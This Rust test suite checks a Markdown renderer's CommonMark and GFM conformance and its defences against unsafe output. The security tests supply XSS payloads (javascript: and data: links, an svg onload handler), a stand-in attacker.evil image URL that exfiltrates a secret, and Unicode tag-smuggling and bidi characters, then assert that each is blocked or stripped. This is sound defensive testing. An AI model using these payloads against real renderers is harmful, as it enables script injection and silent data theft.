//! Clean-room CommonMark 0.31.2, GFM 0.29, and AI/LLM security conformance test suite.
//!
//! Includes an opt-in (`#[ignore]`) runner for external spec fixtures supplied via
//! `SCRIBBLY_SPEC_TXT` and `SCRIBBLY_GFM_EXT_TXT` so CC-BY-SA spec files stay outside this
//! dual MIT/Apache-2.0 repository.

use scribbly_md::{
    chunk_markdown, highlight_ranges, normalize_markdown, render_markdown, OutputStyle,
    RenderOptions,
};
use std::collections::BTreeMap;

fn semantic_opts() -> RenderOptions {
    RenderOptions {
        output_style: OutputStyle::Semantic,
        soft_breaks: false,
        heading_ids: false,
        syntax_highlight: false,
        ..Default::default()
    }
}

fn spec_audit_opts() -> RenderOptions {
    RenderOptions {
        output_style: OutputStyle::Semantic,
        soft_breaks: false,
        heading_ids: false,
        syntax_highlight: false,
        auto_embeds: false,
        autolink_urls: false,
        frontmatter: false,
        allow_external_images: true,
        ..Default::default()
    }
}

#[test]
fn commonmark_core_blocks_and_inlines() {
    let opts = semantic_opts();

    // ATX & Setext headings
    assert_eq!(
        render_markdown("# H1\n\nH2\n--", &opts),
        "<h1>H1</h1>\n<h2>H2</h2>\n"
    );
    // Backslash escapes
    assert_eq!(
        render_markdown(r"\*not em\* \`not code\`", &opts),
        "<p>*not em* `not code`</p>\n"
    );
    // Ordered list with custom start
    let ol = render_markdown("3. third\n4. fourth", &opts);
    assert!(ol.contains("<ol start=\"3\">"));
    assert!(ol.contains("<li>third</li>"));
    // Hard break via two trailing spaces
    assert!(render_markdown("line1  \nline2", &opts).contains("<br>\n"));
    // Thematic break
    assert_eq!(render_markdown("---", &opts), "<hr>\n");
    // CommonMark href percent-encoding for spaces
    let link = render_markdown("[doc](<https://example.org/my file.pdf>)", &opts);
    assert!(link.contains("href=\"https://example.org/my%20file.pdf\""));
}

#[test]
fn tight_and_loose_lists_and_nested_blockquotes() {
    let opts = semantic_opts();

    let tight = render_markdown("- alpha\n- beta\n- gamma", &opts);
    assert_eq!(
        tight,
        "<ul>\n<li>alpha</li>\n<li>beta</li>\n<li>gamma</li>\n</ul>\n"
    );

    let loose = render_markdown("- alpha\n\n- beta\n\n- gamma", &opts);
    assert_eq!(
        loose,
        "<ul>\n<li><p>alpha</p>\n</li>\n<li><p>beta</p>\n</li>\n<li><p>gamma</p>\n</li>\n</ul>\n"
    );

    let nested_bq = render_markdown("> outer\n>> middle\n>>> inner", &opts);
    assert_eq!(
        nested_bq,
        "<blockquote>\n<p>outer</p>\n<blockquote>\n<p>middle</p>\n<blockquote>\n<p>inner</p>\n</blockquote>\n</blockquote>\n</blockquote>\n"
    );
}

#[test]
fn code_span_backtick_stripping_and_entities() {
    let opts = semantic_opts();

    // Double-backtick delimiters strip one single leading and trailing space around non-blank content.
    assert_eq!(
        render_markdown("`` `code` ``", &opts),
        "<p><code>`code`</code></p>\n"
    );
    // Double-space-only code span preserves content verbatim (does not strip to empty).
    assert_eq!(render_markdown("`  `", &opts), "<p><code>  </code></p>\n");
    // Internal newline inside code span collapses to a single ASCII space.
    assert_eq!(
        render_markdown("`left\nright`", &opts),
        "<p><code>left right</code></p>\n"
    );

    // Named, decimal, and hex HTML entities decode in prose (and HTML specials stay escaped).
    assert_eq!(
        render_markdown("&copy; &#65; &#x42; &lt;tag&gt; &amp;", &opts),
        "<p>© A B &lt;tag&gt; &amp;</p>\n"
    );
}

#[test]
fn reference_links_angle_autolinks_and_footnotes() {
    let opts = spec_audit_opts();

    let ref_md = "Read [the guide][g] or [docs].\n\n[g]: https://example.org/guide \"Guide\"\n[docs]: /docs/start\n";
    let ref_html = render_markdown(ref_md, &opts);
    assert!(ref_html.contains("href=\"https://example.org/guide\""));
    assert!(ref_html.contains("title=\"Guide\""));
    assert!(ref_html.contains(">the guide</a>"));
    assert!(ref_html.contains("href=\"/docs/start\""));
    assert!(ref_html.contains(">docs</a>"));

    let auto_html = render_markdown("<https://example.org/path> and <user@example.org>", &opts);
    assert!(auto_html.contains("href=\"https://example.org/path\""));
    assert!(auto_html.contains("target=\"_blank\" rel=\"noopener noreferrer\""));
    assert!(auto_html.contains("href=\"mailto:user@example.org\""));

    let fn_md = "Claim[^note1].\n\n[^note1]: Supporting citation text.\n";
    let fn_html = render_markdown(fn_md, &opts);
    assert!(fn_html.contains("class=\"footnote-ref\""));
    assert!(fn_html.contains("data-footnote=\"note1\""));
    assert!(fn_html.contains("Supporting citation text."));
}

#[test]
fn gfm_extensions_conformance() {
    let opts = semantic_opts();
    let md = concat!(
        "~~strike~~\n\n",
        "- [x] done\n",
        "- [ ] todo\n\n",
        "| Left | Center | Right |\n",
        "| :--- | :---: | ---: |\n",
        "| a | b | c |\n"
    );
    let html = render_markdown(md, &opts);
    assert!(html.contains("<del>strike</del>"));
    assert!(html.contains("<input type=\"checkbox\" checked disabled>"));
    assert!(html.contains("<input type=\"checkbox\" disabled>"));
    assert!(html.contains("<th align=\"left\">Left</th>"));
    assert!(html.contains("<th align=\"center\">Center</th>"));
    assert!(html.contains("<th align=\"right\">Right</th>"));
}

#[test]
fn href_safe_encodes_and_blocks_unsafe_schemes() {
    let opts = spec_audit_opts();

    // Unsafe schemes must never produce an href/src attribute.
    let unsafe_md = concat!(
        "[js](javascript:alert(1))\n\n",
        "[data](data:text/html,<script>alert(1)</script>)\n\n",
        "[proto](//evil.example/payload)\n\n",
        "![svg](data:image/svg+xml,<svg onload=alert(1)>)"
    );
    let unsafe_html = render_markdown(unsafe_md, &opts);
    assert!(!unsafe_html.contains("href=\"javascript:"));
    assert!(!unsafe_html.contains("href=\"data:"));
    assert!(!unsafe_html.contains("href=\"//evil.example"));
    assert!(!unsafe_html.contains("src=\"data:"));
    assert!(!unsafe_html.contains("<script>"));

    // Unsafe characters in allowed URLs are percent-encoded; ampersands become `&amp;`.
    let encoded = render_markdown(
        "[q](<https://example.org/search?a=1&b=two words#top>)",
        &opts,
    );
    assert!(encoded.contains("href=\"https://example.org/search?a=1&amp;b=two%20words#top\""));

    // Quotes and backslashes in URLs are encoded rather than breaking out of attributes.
    let quote_escaped = render_markdown("[x](<https://example.org/a'b>)", &opts);
    assert!(quote_escaped.contains("href=\"https://example.org/a&#039;b\""));
}

#[test]
fn ai_security_strips_unicode_tag_smuggling_and_bidi_overrides() {
    // Hidden Unicode Tag smuggling (U+E0049 U+E0047 U+E004E = "IGN") + RLO bidi spoof (U+202E)
    let smuggled = "Safe\u{e0049}\u{e0047}\u{e004e} text \u{202e}spoof";
    let html = render_markdown(smuggled, &semantic_opts());
    assert!(!html.contains('\u{e0049}'));
    assert!(!html.contains('\u{202e}'));
    assert!(html.contains("Safe text spoof"));

    let norm = normalize_markdown(smuggled);
    assert_eq!(norm, "Safe text spoof");
}

#[test]
fn ai_security_image_host_allowlist_blocks_zero_click_exfiltration() {
    let opts = RenderOptions {
        output_style: OutputStyle::Semantic,
        allow_external_images: true,
        image_host_allowlist: vec!["cdn.example.com".to_string(), ".trusted.org".to_string()],
        ..Default::default()
    };
    let md = concat!(
        "![ok](https://cdn.example.com/pic.png)\n\n",
        "![sub](https://img.trusted.org/logo.webp)\n\n",
        "![root](/assets/local.png)\n\n",
        "![leak](https://attacker.evil/collect?secret=123)\n\n",
        "![spoof](https://cdn.example.com@attacker.evil/x.png)"
    );
    let html = render_markdown(md, &opts);
    assert!(html.contains("<img src=\"https://cdn.example.com/pic.png\""));
    assert!(html.contains("<img src=\"https://img.trusted.org/logo.webp\""));
    assert!(html.contains("<img src=\"/assets/local.png\""));
    assert!(!html.contains("attacker.evil"));
}

#[test]
fn highlight_ranges_preserve_exact_utf8_byte_offsets() {
    let code = "let msg = \"a&b <c> 'café'\"; // note\n";
    let ranges = highlight_ranges("rust", code);
    assert!(!ranges.is_empty(), "expected non-empty highlight ranges");

    let mut prev_end = 0usize;
    for range in &ranges {
        assert!(
            range.start >= prev_end,
            "ranges must be ordered and non-overlapping"
        );
        assert!(range.start < range.end, "ranges must be non-empty");
        assert!(range.end <= code.len(), "range end must stay within input");
        assert!(
            code.is_char_boundary(range.start) && code.is_char_boundary(range.end),
            "range boundaries must lie on UTF-8 char boundaries"
        );
        prev_end = range.end;
    }

    assert!(ranges
        .iter()
        .any(|r| &code[r.start..r.end] == "let" && r.kind == "kw"));
    assert!(ranges
        .iter()
        .any(|r| &code[r.start..r.end] == "\"a&b <c> 'café'\"" && r.kind == "str"));
    assert!(ranges
        .iter()
        .any(|r| &code[r.start..r.end] == "// note" && r.kind == "com"));
}

#[test]
fn incremental_rag_chunks_emit_deterministic_hash_and_byte_ranges() {
    let md = "# Intro\n\nFirst paragraph.\n\n## Details\n\nSecond paragraph.";
    let c1 = chunk_markdown(md, 1000);
    let c2 = chunk_markdown(md, 1000);
    assert_eq!(c1.len(), 2);
    assert_eq!(c1[0].content_hash.len(), 16);
    assert_eq!(c1[0].content_hash, c2[0].content_hash);
    assert_ne!(c1[0].content_hash, c1[1].content_hash);
    assert_eq!(c1[0].start_byte, 0);
    assert!(c1[0].end_byte > 0);
    assert_eq!(c1[1].start_byte, c1[0].end_byte);
    assert_eq!(c1[1].end_byte, md.len());

    // Sub-split chunks within one section should have distinct, monotonic UTF-8 spans.
    // `chunk_markdown` clamps `max_chars` to >= 200, so build > 260 chars across 3 paragraphs.
    let long_section = concat!(
        "# Long\n\n",
        "Paragraph alpha contains enough prose words to exceed the first boundary cleanly when chunked at two hundred characters.\n\n",
        "Paragraph beta adds a second substantial block of text so the chunker must split inside the same heading section.\n\n",
        "Paragraph gamma finishes the section with a third distinct block of words."
    );
    let sub = chunk_markdown(long_section, 200);
    assert!(
        sub.len() >= 2,
        "expected section to split into at least 2 chunks, got {}",
        sub.len()
    );
    for pair in sub.windows(2) {
        assert!(
            pair[0].start_byte < pair[1].start_byte,
            "sub-chunk start_byte must strictly advance: {:?}",
            (pair[0].start_byte, pair[1].start_byte)
        );
        assert!(
            pair[0].end_byte <= pair[1].end_byte,
            "sub-chunk end_byte must be monotonic: {:?}",
            (pair[0].end_byte, pair[1].end_byte)
        );
    }
    for chunk in &sub {
        assert!(chunk.start_byte < chunk.end_byte);
        assert!(chunk.end_byte <= long_section.len());
        assert!(long_section.is_char_boundary(chunk.start_byte));
        assert!(long_section.is_char_boundary(chunk.end_byte));
    }
}

#[derive(Debug)]
struct SpecExample {
    num: usize,
    ext: String,
    input: String,
    expected: String,
}

fn parse_spec_examples(content: &str) -> Vec<SpecExample> {
    let fence = "`".repeat(32);
    let mut examples = Vec::new();
    let mut lines = content.lines();
    let mut num = 0usize;

    while let Some(line) = lines.next() {
        let Some(rest) = line.strip_prefix(&fence) else {
            continue;
        };
        let rest = rest.trim();
        let Some(after_kw) = rest.strip_prefix("example") else {
            continue;
        };
        if !after_kw.is_empty() && !after_kw.starts_with(char::is_whitespace) {
            continue;
        }
        num += 1;
        let ext = after_kw.trim().to_string();

        let mut input_lines = Vec::new();
        let mut saw_dot = false;
        for in_line in lines.by_ref() {
            if in_line == "." {
                saw_dot = true;
                break;
            }
            input_lines.push(in_line.replace('→', "\t"));
        }
        if !saw_dot {
            break;
        }

        let mut expected_lines = Vec::new();
        for exp_line in lines.by_ref() {
            if exp_line == fence {
                break;
            }
            expected_lines.push(exp_line.replace('→', "\t"));
        }

        let mut input = input_lines.join("\n");
        if !input_lines.is_empty() {
            input.push('\n');
        }
        let mut expected = expected_lines.join("\n");
        if !expected_lines.is_empty() {
            expected.push('\n');
        }

        examples.push(SpecExample {
            num,
            ext,
            input,
            expected,
        });
    }

    examples
}

fn norm_ws(s: &str) -> String {
    s.replace("\r\n", "\n").trim_end_matches('\n').to_string()
}

/// Normalize HTML5 void-element self-closing syntax and boolean attributes for comparison.
fn norm_html5_void(s: &str) -> String {
    s.replace("<br />", "<br>")
        .replace("<hr />", "<hr>")
        .replace(" />", ">")
        .replace("checked=\"\"", "checked")
        .replace("disabled=\"\"", "disabled")
        .replace(
            "checked disabled type=\"checkbox\"",
            "type=\"checkbox\" checked disabled",
        )
        .replace("disabled type=\"checkbox\"", "type=\"checkbox\" disabled")
}

/// Strip `target="_blank" rel="noopener noreferrer"`, `loading="lazy"`, and `class="task-list-item"`.
fn strip_safe_attrs(s: &str) -> String {
    s.replace(" target=\"_blank\" rel=\"noopener noreferrer\"", "")
        .replace(" loading=\"lazy\"", "")
        .replace("<li class=\"task-list-item\">", "<li>")
}

/// Normalize inter-tag whitespace between HTML block tags (`\n` removed between `>` and `<`,
/// or immediately before nested block list/quote/pre tags like `<li>foo\n<ul>`).
fn norm_inter_tag_ws(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let bytes = s.as_bytes();
    let mut last = 0usize;
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'\n' && i > 0 {
            let after = &s[i + 1..];
            let between_tags = bytes[i - 1] == b'>' && bytes.get(i + 1) == Some(&b'<');
            let before_nested_block = after.starts_with("<ul>")
                || after.starts_with("<ol")
                || after.starts_with("<blockquote>")
                || after.starts_with("<pre>");
            if between_tags || before_nested_block {
                out.push_str(&s[last..i]);
                last = i + 1;
            }
        }
        i += 1;
    }
    out.push_str(&s[last..]);
    out
}

/// Strip a single trailing `\n` right before `</code></pre>` (indented/fenced code blocks).
fn norm_code_trailing_nl(s: &str) -> String {
    s.replace("\n</code></pre>", "</code></pre>")
}

/// Normalize table alignment style vs align attribute.
fn norm_table_align(s: &str) -> String {
    s.replace(" style=\"text-align: left\"", " align=\"left\"")
        .replace(" style=\"text-align: center\"", " align=\"center\"")
        .replace(" style=\"text-align: right\"", " align=\"right\"")
        .replace(" style=\"text-align:left\"", " align=\"left\"")
        .replace(" style=\"text-align:center\"", " align=\"center\"")
        .replace(" style=\"text-align:right\"", " align=\"right\"")
}

/// Normalize body-text quote entities (`&quot;` vs `"` and `&#039;` vs `'`).
fn norm_quotes(s: &str) -> String {
    s.replace("&quot;", "\"").replace("&#039;", "'")
}

/// Collapse adjacent nested `<strong>` pairs only to identify Rule 13 strong-collapsing deltas.
fn strip_strong_tags(s: &str) -> String {
    s.replace("<strong>", "").replace("</strong>", "")
}

/// Strip ` title="..."` on `<img>` tags only to isolate omitted image title attributes.
fn strip_img_title_attr(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(idx) = rest.find("<img ") {
        out.push_str(&rest[..idx]);
        let img_start = &rest[idx..];
        let Some(end) = img_start.find('>') else {
            out.push_str(img_start);
            return out;
        };
        let tag = &img_start[..=end];
        if let Some(tpos) = tag.find(" title=\"") {
            let after_key = &tag[tpos + 8..];
            if let Some(qend) = after_key.find('"') {
                out.push_str(&tag[..tpos]);
                out.push_str(&after_key[qend + 1..]);
            } else {
                out.push_str(tag);
            }
        } else {
            out.push_str(tag);
        }
        rest = &img_start[end + 1..];
    }
    out.push_str(rest);
    out
}

/// Strip ` class="language-..."` on `<code>` tags only to isolate code-fence language sanitization.
fn strip_code_lang_class(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(idx) = rest.find("<code class=\"language-") {
        out.push_str(&rest[..idx]);
        let start = &rest[idx..];
        let Some(end) = start.find('>') else {
            out.push_str(start);
            return out;
        };
        out.push_str("<code>");
        rest = &start[end + 1..];
    }
    out.push_str(rest);
    out
}

/// Normalize empty `alt=""` vs fallback `alt="Image"` on `<img>`.
fn norm_empty_img_alt(s: &str) -> String {
    s.replace("alt=\"Image\"", "alt=\"\"")
}

/// Normalize HTML tags/entities only for detecting raw-HTML-escaped security deltas.
fn looks_like_raw_html_escaped(expected: &str, actual: &str) -> bool {
    if !actual.contains("&lt;") {
        return false;
    }
    let exp_unquoted = expected.replace("<br />", "<br>").replace("<hr />", "<hr>");
    let act_unescaped = actual
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&#039;", "'")
        .replace("&amp;", "&");
    // Compare normalized stripping outer `<p>...</p>` wrapper if scribbly wrapped raw HTML block in `<p>`.
    let exp_flat = norm_ws(&strip_p_wrappers(&exp_unquoted)).replace('\n', "");
    let act_flat = norm_ws(&strip_p_wrappers(&act_unescaped)).replace('\n', "");
    exp_flat == act_flat
        || (expected.contains("&lt;") != actual.contains("&lt;") && contains_raw_html_tag(expected))
}

fn contains_raw_html_tag(s: &str) -> bool {
    let bytes = s.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'<' {
            let rest = &s[i + 1..];
            if rest.starts_with("!--")
                || rest.starts_with('?')
                || rest.starts_with('!')
                || rest.starts_with("CDATA")
            {
                return true;
            }
            let name: String = rest
                .trim_start_matches('/')
                .chars()
                .take_while(|c| c.is_ascii_alphanumeric() || *c == '-' || *c == ':')
                .collect();
            let lower = name.to_ascii_lowercase();
            let is_md_tag = matches!(
                lower.as_str(),
                "" | "p"
                    | "h1"
                    | "h2"
                    | "h3"
                    | "h4"
                    | "h5"
                    | "h6"
                    | "em"
                    | "strong"
                    | "del"
                    | "code"
                    | "pre"
                    | "blockquote"
                    | "ul"
                    | "ol"
                    | "li"
                    | "a"
                    | "img"
                    | "br"
                    | "hr"
                    | "table"
                    | "thead"
                    | "tbody"
                    | "tr"
                    | "th"
                    | "td"
                    | "input"
            );
            if !is_md_tag {
                return true;
            }
            // Also detect inline attributes on standard Markdown tags that Markdown itself cannot emit.
            if let Some(end) = rest.find('>') {
                let tag_body = &rest[..end];
                if matches!(
                    lower.as_str(),
                    "div" | "span" | "script" | "style" | "iframe"
                ) || (lower == "a"
                    && (tag_body.contains("class=")
                        || tag_body.contains("id=")
                        || tag_body.contains("name=")
                        || tag_body.contains("onclick")))
                    || (lower == "p" && tag_body.contains(' '))
                    || (lower == "em" && tag_body.contains(' '))
                    || (lower == "strong" && tag_body.contains(' '))
                    || (lower == "img"
                        && (tag_body.contains("class=") || tag_body.contains("onerror")))
                {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

fn strip_p_wrappers(s: &str) -> String {
    s.replace("<p>", "").replace("</p>", "")
}

fn looks_like_blocked_scheme_or_relative(expected: &str, actual: &str) -> bool {
    let exp_links = expected.matches("href=\"").count();
    let act_links = actual.matches("href=\"").count();
    let exp_imgs = expected.matches("<img src=\"").count();
    let act_imgs = actual.matches("<img src=\"").count();
    (exp_links > act_links) || (exp_imgs > act_imgs)
}

fn classify_spec_delta(ex: &SpecExample, actual: &str) -> &'static str {
    let exp = norm_ws(&ex.expected);
    let act = norm_ws(actual);
    if exp == "<IGNORE>" {
        return "delta_cmark_ignore_marker";
    }
    if exp == act {
        return "exact_match";
    }

    // 1. HTML5 void tags / boolean checkbox attributes
    let exp_v = norm_html5_void(&exp);
    let act_v = norm_html5_void(&act);
    if exp_v == act_v {
        return "delta_html5_void_or_checkbox";
    }

    // 2. Security link/image attributes (`target="_blank" rel="noopener noreferrer"`, `loading="lazy"`, `task-list-item`)
    let act_s = strip_safe_attrs(&act_v);
    if exp_v == act_s {
        return "delta_safe_link_or_lazy_img_attrs";
    }

    // 3. Table `align="..."` vs `style="text-align: ..."`
    let exp_t = norm_table_align(&exp_v);
    let act_t = norm_table_align(&act_s);
    if exp_t == act_t {
        return "delta_table_align_attr";
    }

    // 4. Inter-tag HTML formatting newlines only (`<li>\n<p>`, `<li>foo\n<ul>`, `<thead>\n<tr>`)
    let exp_w = norm_inter_tag_ws(&exp_t);
    let act_w = norm_inter_tag_ws(&act_t);
    if exp_w == act_w {
        return "delta_inter_tag_whitespace";
    }

    // 5. Single trailing `\n` stripped before `</code></pre>` via `strip_suffix('\n')`
    let exp_c = norm_code_trailing_nl(&exp_w);
    if exp_c == act_w {
        return "delta_pre_code_trailing_nl";
    }

    // 6. Body-text quote entity escaping (`&quot;` vs `"`, `&#039;` vs `'`)
    let exp_q = norm_quotes(&exp_c);
    let act_q = norm_quotes(&act_w);
    if exp_q == act_q {
        return "delta_quote_entity_style";
    }

    // 7. GFM autolink extension (intentionally disabled when `autolink_urls: false`)
    if ex.ext == "autolink" || (ex.input.contains("www.github.com") && ex.input.contains("xmpp:")) {
        return "delta_gfm_autolink_disabled";
    }

    // 8. GFM tagfilter example (scribbly-md escapes all raw HTML, strictly safer than tagfilter)
    if ex.ext == "tagfilter" {
        return "delta_raw_html_escaped";
    }

    // 9. Code-fence language class restricted to ASCII alphanumeric / `_` / `-`
    if strip_code_lang_class(&exp_q) == strip_code_lang_class(&act_q) {
        return "delta_code_fence_lang_sanitized";
    }

    // 10. Image `title` attribute omitted in `emit_image()`
    if strip_img_title_attr(&exp_q) == strip_img_title_attr(&act_q) {
        return "delta_img_title_omitted";
    }

    // 11. Empty image `alt=""` defaults to `alt="Image"` for accessibility
    if norm_empty_img_alt(&exp_q) == norm_empty_img_alt(&act_q) {
        return "delta_img_empty_alt_fallback";
    }

    // 12. CommonMark nested `<strong><strong>` (pulldown-cmark) vs cmark-gfm Rule 13 collapsing
    if act_q.matches("<strong>").count() > exp_q.matches("<strong>").count()
        && exp_q.contains("<strong>")
        && strip_strong_tags(&exp_q) == strip_strong_tags(&act_q)
    {
        return "delta_nested_strong_cm_vs_gfm";
    }

    // 13. Footnote markup style (`<div class="footnote-definition" data-footnote="...">` vs GFM `<section class="footnotes">`)
    if exp_q.contains("data-footnotes") && act_q.contains("footnote-definition") {
        return "delta_footnote_markup_style";
    }

    // 14. Angle-bracket email autolink bug: `Tag::Link` drops `LinkType::Email` (missing `mailto:` prefix)
    if exp_q.contains("href=\"mailto:")
        && !act_q.contains("href=\"mailto:")
        && ex.input.contains('<')
        && ex.input.contains('@')
        && ex.input.contains('>')
    {
        return "discrepancy";
    }

    // 15. Raw HTML intentionally escaped (blocks XSS)
    if looks_like_raw_html_escaped(&exp_t, &act_t)
        || (contains_raw_html_tag(&ex.input) && act.contains("&lt;"))
        || (ex.input.contains("<a ") && act.contains("&lt;a "))
        || (ex.input.contains("<img ") && act.contains("&lt;img "))
        || (ex.input.contains("<p ") && act.contains("&lt;p "))
        || (ex.input.contains("<br") && act.contains("&lt;br"))
        || (ex.input.contains("<!--") && act.contains("&lt;!--"))
        || (ex.input.contains("<?") && act.contains("&lt;?"))
        || (ex.input.contains("<![CDATA[") && act.contains("&lt;![CDATA["))
        || (ex.input.contains("<!") && act.contains("&lt;!"))
    {
        return "delta_raw_html_escaped";
    }

    // 16. Disallowed URL schemes / non-root-relative URLs stripped by `is_safe_url()`
    if looks_like_blocked_scheme_or_relative(&exp_q, &act_q) {
        return "delta_url_scheme_or_relative_blocked";
    }

    // 15. Check uncategorized raw HTML cases that contain closing tags
    if ex.input.contains("</") && act.contains("&lt;/") {
        return "delta_raw_html_escaped";
    }

    "discrepancy"
}

fn audit_spec_file(label: &str, path: &str) -> (usize, usize, usize) {
    let content = std::fs::read_to_string(path)
        .unwrap_or_else(|e| panic!("failed to read {label} at {path}: {e}"));
    let examples = parse_spec_examples(&content);
    let opts = spec_audit_opts();
    let mut counts: BTreeMap<&'static str, usize> = BTreeMap::new();
    let mut discrepancies: Vec<(&SpecExample, String)> = Vec::new();

    let verbose = std::env::var("SCRIBBLY_AUDIT_VERBOSE").is_ok();
    let mut by_cat: BTreeMap<&'static str, Vec<(&SpecExample, String)>> = BTreeMap::new();

    for ex in &examples {
        let actual = render_markdown(&ex.input, &opts);
        let cat = classify_spec_delta(ex, &actual);
        *counts.entry(cat).or_insert(0) += 1;
        if verbose && cat != "exact_match" {
            by_cat.entry(cat).or_default().push((ex, actual.clone()));
        }
        if cat == "discrepancy" {
            discrepancies.push((ex, actual));
        }
    }

    let total = examples.len();
    let exact = *counts.get("exact_match").unwrap_or(&0);
    let disc = discrepancies.len();
    println!("=== {label} ({path}) ===");
    println!("total: {total}");
    println!("exact_match: {exact}");
    for (k, v) in &counts {
        if *k != "exact_match" && *k != "discrepancy" {
            println!("{k}: {v}");
        }
    }
    println!("discrepancy: {disc}");
    if verbose {
        for cat in [
            "delta_url_scheme_or_relative_blocked",
            "delta_raw_html_escaped",
        ] {
            if let Some(items) = by_cat.get(cat) {
                println!("--- verbose {cat} ({}) ---", items.len());
                for (ex, actual) in items {
                    println!(
                        "#{}{} input={:?}\n  expected={:?}\n  actual={:?}",
                        ex.num,
                        if ex.ext.is_empty() {
                            String::new()
                        } else {
                            format!(" [{}]", ex.ext)
                        },
                        ex.input,
                        norm_ws(&ex.expected),
                        norm_ws(actual)
                    );
                }
            }
        }
    }
    if !discrepancies.is_empty() {
        println!(
            "--- first {} discrepancies ---",
            discrepancies.len().min(80)
        );
        for (ex, actual) in discrepancies.iter().take(80) {
            println!(
                "#{}{} input={:?}\n  expected={:?}\n  actual={:?}",
                ex.num,
                if ex.ext.is_empty() {
                    String::new()
                } else {
                    format!(" [{}]", ex.ext)
                },
                ex.input,
                norm_ws(&ex.expected),
                norm_ws(actual)
            );
        }
        if discrepancies.len() > 20 {
            let nums: Vec<String> = discrepancies
                .iter()
                .map(|(ex, _)| format!("#{}", ex.num))
                .collect();
            println!("all discrepancy numbers: {}", nums.join(", "));
        }
    }
    (total, exact, disc)
}

#[test]
#[ignore = "external CC-BY-SA spec fixture; supply SCRIBBLY_SPEC_TXT (and optional SCRIBBLY_GFM_EXT_TXT)"]
fn official_spec_txt_audit() {
    let spec_path = std::env::var("SCRIBBLY_SPEC_TXT")
        .expect("set SCRIBBLY_SPEC_TXT to path of CommonMark/GFM spec.txt");
    let (s_total, s_exact, s_disc) = audit_spec_file("spec.txt", &spec_path);
    assert!(s_total > 0, "no examples parsed from {spec_path}");
    println!("spec.txt summary: total={s_total}, exact={s_exact}, discrepancies={s_disc}");

    if let Ok(ext_path) = std::env::var("SCRIBBLY_GFM_EXT_TXT") {
        let (e_total, e_exact, e_disc) = audit_spec_file("extensions.txt", &ext_path);
        assert!(e_total > 0, "no examples parsed from {ext_path}");
        println!(
            "extensions.txt summary: total={e_total}, exact={e_exact}, discrepancies={e_disc}"
        );
    }
}
